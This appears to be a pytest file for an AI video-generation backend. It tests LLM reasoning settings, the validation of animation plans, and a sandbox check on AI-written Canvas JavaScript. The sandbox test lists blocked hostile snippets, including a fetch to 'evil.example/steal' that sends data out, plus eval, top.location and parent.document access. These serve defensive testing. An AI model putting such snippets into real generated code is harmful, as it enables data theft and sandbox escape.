"""Tests for Tier-1 (graded reasoning + atmospheric StageKit) & Tier-2 (sandboxed Canvas 2D + Vision QA)."""
from __future__ import annotations

import json
from pathlib import Path
import struct
import wave

import httpx
import pytest


def _write_test_wav(path: Path, seconds: float = 10.0, rate: int = 16000) -> None:
    frames = int(seconds * rate)
    with wave.open(str(path), "wb") as wf:
        wf.setnchannels(1)
        wf.setsampwidth(2)
        wf.setframerate(rate)
        # Non-silent simple triangle wave so _inspect_narration accepts it
        chunk = b"".join(struct.pack("<h", ((i % 64) - 32) * 120) for i in range(frames))
        wf.writeframes(chunk)


SAMPLE_VALID_CANVAS_JS = """(function () {
  window.FlatCanvasScene = function (api) {
    const C = api.C;
    const chapters = [
      [0, '保障核对'],
      [5, '费用拆解'],
    ];
    const cuts = [
      [0, '夜班车进站'],
      [3, '比例演示'],
      [6, '预算分配'],
    ];
    const dissolves = [3, 6];
    function render(t) {
      api.backdrop('night_city', t, 8);
      if (t < 3) {
        const p = api.ease(t, 0, 1.4);
        api.sign(480, 96, 480, '癌症特药金，能赔多少？', 25);
        api.vehicle(-140 + 260 * p, 405, 0.85, '康乐一生示例', Math.ceil(5 * p), 10, t, C.G);
        api.actor(120, 444, 1.05, 1, C.Y, 0.55 + 0.25 * api.sin(t * 3), t);
      } else if (t < 6) {
        const p = api.ease(t, 3, 1.1);
        api.sign(480, 96, 480, '保额比例与报价对照', 25);
        api.meter(310, 265, 340, 130, 10, Math.ceil(5 * p), C.Y, '基本保额 50%');
        api.ticket(680, 265, 250, 150, '报价示例', '3,993 元', C.G, '按合同条款');
        api.actor(110, 444, 1.0, 1, C.Y, 0.8, t);
      } else {
        const p = api.ease(t, 6, 1.1);
        api.sign(480, 96, 480, '家庭预算怎么分配？', 25);
        api.tray(250, 310, 180, 105, '买药', C.G, '专项准备');
        api.tray(480, 310, 180, 105, '护理', C.B, '照护支持');
        api.tray(710, 310, 180, 105, '收入补偿', C.R, '家庭底线');
        api.coin(250 + 230 * p, 195 + 50 * p, 18, '¥');
        api.stamp(740, 178, '以合同为准', C.R, -0.1);
      }
    }
    return { render, chapters, cuts, dissolves };
  };
})();"""


def _make_admin_app(tmp_path: Path):
    from fastapi.testclient import TestClient
    from backend.app.main import create_app

    app = create_app(tmp_path)
    client = TestClient(app)
    resp = client.post("/api/auth/login", json={"username": "admin", "password": "admin"})
    assert resp.status_code == 200, resp.text
    return app, client


def test_director_reasoning_effort_setting_and_llm_payload(tmp_path):
    from backend.app.video_director import _call_director_llm

    app, client = _make_admin_app(tmp_path)

    # 1. Valid setting saved & exposed
    resp = client.put("/api/settings", json={"model": {
        "enabled": True,
        "base_url": "https://api.apikey.fan/v1",
        "model": "gpt-6.3-astra",
        "api_key": "sk-test-reasoning-key",
        "director_reasoning_effort": "auto",
    }})
    assert resp.status_code == 200
    assert resp.json()["model"]["director_reasoning_effort"] == "auto"

    # 2. Invalid effort rejected
    bad = client.put("/api/settings", json={"model": {"director_reasoning_effort": "ultra"}})
    assert bad.status_code == 422

    # 3. Verify outgoing payloads across requested efforts
    captured: list[dict] = []

    def handler(request: httpx.Request) -> httpx.Response:
        captured.append(json.loads(request.content.decode("utf-8")))
        return httpx.Response(200, json={
            "choices": [{"message": {"content": '{"ok": true}'}, "finish_reason": "stop"}],
        })

    app.state.integration_transport = httpx.MockTransport(handler)
    try:
        # Medium effort -> sends reasoning_effort='medium', does NOT disable thinking
        out_med = _call_director_llm(
            app, system_prompt="sys", user_payload="usr", max_tokens=3000, reasoning_effort="medium",
        )
        assert out_med == '{"ok": true}'
        assert captured[-1]["reasoning_effort"] == "medium"
        assert "thinking" not in captured[-1]

        # High effort -> sends reasoning_effort='high', bumps max_tokens >= 6400
        _call_director_llm(
            app, system_prompt="sys", user_payload="usr", max_tokens=3000, reasoning_effort="high",
        )
        assert captured[-1]["reasoning_effort"] == "high"
        assert captured[-1]["max_tokens"] >= 6400
        assert "thinking" not in captured[-1]

        # Utility call (reasoning_effort=None) on deepseek-flash reasoning model -> disables uncontrolled thinking
        r_ds = client.put("/api/settings", json={"model": {"model": "deepseek-flash"}})
        assert r_ds.status_code == 200
        _call_director_llm(
            app, system_prompt="sys", user_payload="usr", max_tokens=400, reasoning_effort=None,
        )
        assert "reasoning_effort" not in captured[-1]
        assert captured[-1].get("thinking") == {"type": "disabled"}

        # Admin override to 'low' overrides requested 'high'
        r2 = client.put("/api/settings", json={"model": {"model": "gpt-6.3-astra", "director_reasoning_effort": "low"}})
        assert r2.status_code == 200
        _call_director_llm(
            app, system_prompt="sys", user_payload="usr", max_tokens=3000, reasoning_effort="high",
        )
        assert captured[-1]["reasoning_effort"] == "low"
        assert "thinking" not in captured[-1]
    finally:
        app.state.integration_transport = None


def test_tier1_flat_plan_themes_actor_structured_props_and_dissolve():
    from scripts.flat_runtime import require_flat_plan, sanitize_flat_plan

    captions = [
        [0.0, 4.0, "先看三十万保额的百分之五十比例和实际报价三千九百元。"],
        [4.0, 8.0, "再看买药和护理的预算怎么安排，顺便核对合同条款。"],
    ]
    raw = {
        "title": "保障预算拆解",
        "topic": "保额与预算",
        "theme": "night_city",
        "chapters": [
            {"from": 0.0, "title": "看清比例"},
            {"from": 4.0, "title": "家庭分配"},
        ],
        "acts": [
            {
                "from": 0.0,
                "to": 4.0,
                "stage": "object_scene",
                "pot": "比例与报价",
                "props": {
                    "title": "比例与报价对照",
                    "backdrop": "night_city",
                    "actor": {"side": "left", "coat": "gold", "mood": "point"},
                    "items": [
                        {
                            "kind": "meter",
                            "label": "给付比例",
                            "anchor": "百分之五十",
                            "motion": "rise",
                            "total": 10,
                            "filled": 5,
                            "unit_text": "50% 保额",
                            "caption": "每格10%",
                            "tone": "gold",
                        },
                        {
                            "kind": "ticket",
                            "label": "报价示例",
                            "anchor": "实际报价",
                            "motion": "slide",
                            "head": "保障方案A",
                            "value": "3,900元",
                            "foot": "每年保费",
                            "tone": "teal",
                        },
                    ],
                },
            },
            {
                "from": 4.0,
                "to": 8.0,
                "stage": "object_scene",
                "pot": "预算分配",
                "props": {
                    "title": "家庭预算分配",
                    "items": [
                        {
                            "kind": "bin",
                            "label": "买药支出",
                            "anchor": "买药",
                            "motion": "rise",
                            "tag": "买药",
                            "value": "专项预留",
                            "tone": "teal",
                        },
                        {
                            "kind": "drawn",
                            "label": "合同条款",
                            "anchor": "合同条款",
                            "motion": "pulse",
                            "badge": "2027",
                            "layers": [
                                ["white", "M 20 15 L 80 15 L 80 85 L 20 85 Z"],
                                ["teal", "M 30 35 L 70 35 L 70 45 L 30 45 Z"],
                            ],
                        },
                    ],
                },
            },
        ],
    }

    plan = sanitize_flat_plan(raw, title="保障预算拆解", body="", captions=captions, duration=8.0, strict=True)
    checked = require_flat_plan(plan, 8.0)

    assert checked["theme"] == "night_city"
    assert len(checked["chapters"]) == 2
    assert checked["shots"][0]["trans"] == "cut"
    assert checked["shots"][1]["trans"] == "dissolve"
    sfx_actions = [a["action"] for a in checked["actions"]]
    assert "whoosh" in sfx_actions
    assert "select" in sfx_actions
    assert "press" in sfx_actions

    # Validation rejects invalid meter filled > total
    bad_raw = json.loads(json.dumps(raw))
    bad_raw["acts"][0]["props"]["items"][0]["filled"] = 12
    with pytest.raises(ValueError, match="meter"):
        sanitize_flat_plan(bad_raw, title="t", body="", captions=captions, duration=8.0, strict=True)


def test_tier2_flat_canvas_sandbox_validator():
    from scripts.flat_canvas_sandbox import validate_flat_canvas_js

    ok, reason = validate_flat_canvas_js(SAMPLE_VALID_CANVAS_JS, check_node_syntax=True)
    assert ok, reason

    # Normal Canvas geometry variables / comments named `top`, `frames`, `parent`, `self` must NOT false-positive!
    benign_with_geometry_vars = SAMPLE_VALID_CANVAS_JS.replace(
        "const W = 960;",
        "// top panel & frames helper\nconst W = 960; const top = 120; const frames = 30; const box = { top: 80, parent: 1 };",
    )
    ok_benign, reason_benign = validate_flat_canvas_js(benign_with_geometry_vars, check_node_syntax=True)
    assert ok_benign, reason_benign

    # Malicious / non-deterministic samples must all be blocked
    bad_cases = [
        SAMPLE_VALID_CANVAS_JS.replace("api.sin(t * 3)", "Math.random()"),
        SAMPLE_VALID_CANVAS_JS + "\nfetch('https://evil.example/steal');",
        SAMPLE_VALID_CANVAS_JS.replace("api.backdrop", "document.body; api.backdrop"),
        SAMPLE_VALID_CANVAS_JS + "\nwindow.location = 'x';",
        SAMPLE_VALID_CANVAS_JS + "\nglobalThis.alert(1);",
        SAMPLE_VALID_CANVAS_JS + "\nparent.document.title = 'x';",
        SAMPLE_VALID_CANVAS_JS + "\ntop.location = 'x';",
        SAMPLE_VALID_CANVAS_JS + "\neval('1+1');",
        SAMPLE_VALID_CANVAS_JS + "\nsetTimeout(() => {}, 10);",
        SAMPLE_VALID_CANVAS_JS + "\nconst x = ({}).__proto__;",
        SAMPLE_VALID_CANVAS_JS + "\nfunction broken( { ",
    ]
    for code in bad_cases:
        passed, msg = validate_flat_canvas_js(code, check_node_syntax=True)
        assert not passed, f"Should have rejected code: {code[-80:]}"
        assert msg


def test_tier2_flat_refined_pipeline_with_vlm_repair_and_client_bundle(tmp_path, monkeypatch):
    from backend.app.local_workshop.timeline_bundler import prepare_flat_bundle
    from backend.app.pixel_media import direct_video_inputs

    app, client = _make_admin_app(tmp_path / "app_data")

    client.put("/api/settings", json={"model": {
        "enabled": True,
        "base_url": "https://api.apikey.fan/v1",
        "model": "gpt-6.3-astra",
        "api_key": "sk-test-key",
        "director_reasoning_effort": "auto",
    }})

    work = tmp_path / "job_flat_refined"
    work.mkdir(parents=True)
    _write_test_wav(work / "narration.wav", seconds=9.0)
    captions = [
        [0.0, 3.0, "癌症特药金能赔多少，先看第一道关。"],
        [3.0, 6.0, "按基本保额的百分之五十计算，保费示例三千九百九十三元。"],
        [6.0, 9.0, "最后看家庭预算怎么分给买药、护理和收入补偿。"],
    ]
    (work / "captions.json").write_text(json.dumps(captions, ensure_ascii=False), encoding="utf-8")

    # Mock LLM calls: 1) blueprint, 2) initial canvas js, 3) vision QA fail -> 4) repaired canvas js, 5) vision QA pass
    llm_step = {"n": 0}
    blueprint_json = json.dumps({
        "brief": {
            "question": "癌症特药金能赔多少、预算怎么分",
            "point": "按合同比例和目录核对，并按家庭支出分配预算",
            "thread": "夜色站台与10窗列车贯穿比例、报价票据与三项预算托盘",
        },
        "title": "特药金与家庭预算拆解",
        "theme": "night_city",
        "visual_metaphor": "夜色站台列车亮窗比例+对比票据+三托盘投币分配",
        "chapters": [{"from": 0.0, "title": "比例核对"}, {"from": 6.0, "title": "预算分配"}],
        "cuts": [
            {"from": 0.0, "to": 3.0, "scene": "intro", "label": "夜班车进站", "visual_beat": "列车进站亮起5扇窗", "sfx": "whoosh"},
            {"from": 3.0, "to": 6.0, "scene": "ratio", "label": "比例与报价", "visual_beat": "计量格与报价票据对比", "sfx": "select"},
            {"from": 6.0, "to": 9.0, "scene": "budget", "label": "三项分配", "visual_beat": "硬币落入买药护理收入托盘", "sfx": "press"},
        ],
    }, ensure_ascii=False)

    def mock_handler(request: httpx.Request) -> httpx.Response:
        llm_step["n"] += 1
        req_body = json.loads(request.content.decode("utf-8"))
        # Detect vision audit call (content is list with image_url)
        user_content = req_body["messages"][-1]["content"]
        if isinstance(user_content, list):
            if llm_step.get("qa_calls", 0) == 0:
                llm_step["qa_calls"] = 1
                return httpx.Response(200, json={"choices": [{"message": {"content": json.dumps({
                    "passed": False,
                    "summary": "第2帧右侧票据略偏低，微调上移12px",
                    "issues": [{"timecode": "00:04", "type": "重叠遮挡", "problem": "票据偏低", "fix": "票据上移至y=250"}],
                    "fix_prompt": "将第2幕票据卡片上移至y=250避免接近底部字幕区",
                }, ensure_ascii=False)}, "finish_reason": "stop"}]})
            return httpx.Response(200, json={"choices": [{"message": {"content": json.dumps({
                "passed": True,
                "summary": "5帧构图清晰无遮挡，验收通过",
                "issues": [],
                "fix_prompt": "",
            }, ensure_ascii=False)}, "finish_reason": "stop"}]})

        if llm_step["n"] == 1:
            assert req_body.get("reasoning_effort") == "high"
            return httpx.Response(200, json={"choices": [{"message": {"content": blueprint_json}, "finish_reason": "stop"}]})
        assert req_body.get("reasoning_effort") == "high"
        return httpx.Response(200, json={"choices": [{"message": {"content": SAMPLE_VALID_CANVAS_JS}, "finish_reason": "stop"}]})

    # Mock smoke_check_flat_canvas to avoid requiring headless browser in unit test (separate real-Chromium test below)
    def fake_smoke(scene_js, *, duration, subtitles, title="", chapters=None, cuts=None, owner_persona=None, out_dir=None, sample_times=None):
        from PIL import Image
        out = Path(out_dir) if out_dir else (tmp_path / "previews")
        out.mkdir(parents=True, exist_ok=True)
        frames = []
        for idx, t in enumerate([0.8, 2.5, 4.5, 6.8, 8.2]):
            fp = out / f"preview_{idx}.jpg"
            Image.new("RGB", (320, 180), (20 + idx * 30, 50 + idx * 20, 90)).save(fp, format="JPEG")
            frames.append({"time": t, "path": str(fp), "mean_luma": 65.0 + idx * 10, "std_luma": 28.0})
        return {"ok": True, "reason": "ok", "errors": [], "frames": frames}

    monkeypatch.setattr("scripts.flat_canvas_sandbox.smoke_check_flat_canvas", fake_smoke)

    app.state.integration_transport = httpx.MockTransport(mock_handler)
    try:
        payload = {
            "scheme": "flat",
            "variant": "vector",
            "quality": "refined",
            "title": "特药金与家庭预算拆解",
            "body": "癌症特药金按基本保额百分之五十计算，保费示例三千九百九十三元，家庭预算分配给买药护理和收入补偿。",
            "prompt": "",
            "strict_ai_director": True,
        }
        direct_video_inputs(app, work, payload, lambda *_a, **_kw: None)

        assert (work / "flat_blueprint.json").is_file()
        assert (work / "flat_canvas_scene.js").is_file()
        assert (work / "flat_canvas_qa_report.json").is_file()
        qa = json.loads((work / "flat_canvas_qa_report.json").read_text(encoding="utf-8"))
        assert qa["smoke_ok"] is True
        assert qa["vlm_qa_used"] is True
        assert qa["vlm_qa_passed"] is True
        assert qa["auto_repaired"] is True

        # Thick-client bundler must detect Tier-2 flat_canvas_scene.js cleanly!
        bundle = prepare_flat_bundle(work, payload, client_preprocess=True)
        assert bundle["render_meta"]["lanshu_engine"] == "client_flat_canvas_2d"
        assert bundle["render_meta"]["storyboard_source"] == "ai_flat_canvas_refined"
        assert Path(bundle["bundle_archive"]).is_file()
    finally:
        app.state.integration_transport = None


def test_real_chromium_smoke_check_flat_canvas(tmp_path):
    """Real headless Chromium 1920x1080 smoke verification of Tier-2 flat_canvas_host.html + scene.js."""
    from scripts.flat_canvas_sandbox import smoke_check_flat_canvas
    from scripts.flat_runtime import runtime_ready

    if not runtime_ready():
        pytest.skip("Flat Chromium runtime not installed in this environment")

    captions = [
        [0.0, 3.0, "癌症特药金能赔多少，先看第一道关。"],
        [3.0, 6.0, "按基本保额 50% 计算，示例保费 3,993 元。"],
        [6.0, 9.0, "家庭预算分成买药、护理和收入补偿三笔。"],
    ]
    out_dir = tmp_path / "chromium_previews"
    res = smoke_check_flat_canvas(
        SAMPLE_VALID_CANVAS_JS,
        duration=9.0,
        subtitles=captions,
        title="特药金与家庭预算拆解",
        chapters=[{"from": 0.0, "title": "保障核对"}, {"from": 6.0, "title": "预算分配"}],
        cuts=[{"from": 0.0, "label": "夜班车进站"}, {"from": 3.0, "label": "比例与报价"}, {"from": 6.0, "label": "三项分配"}],
        out_dir=out_dir,
    )
    assert res["ok"], f"Real Chromium smoke check failed: {res}"
    assert len(res["frames"]) == 5
    for fr in res["frames"]:
        assert Path(fr["path"]).is_file()
        assert fr["std_luma"] > 10.0
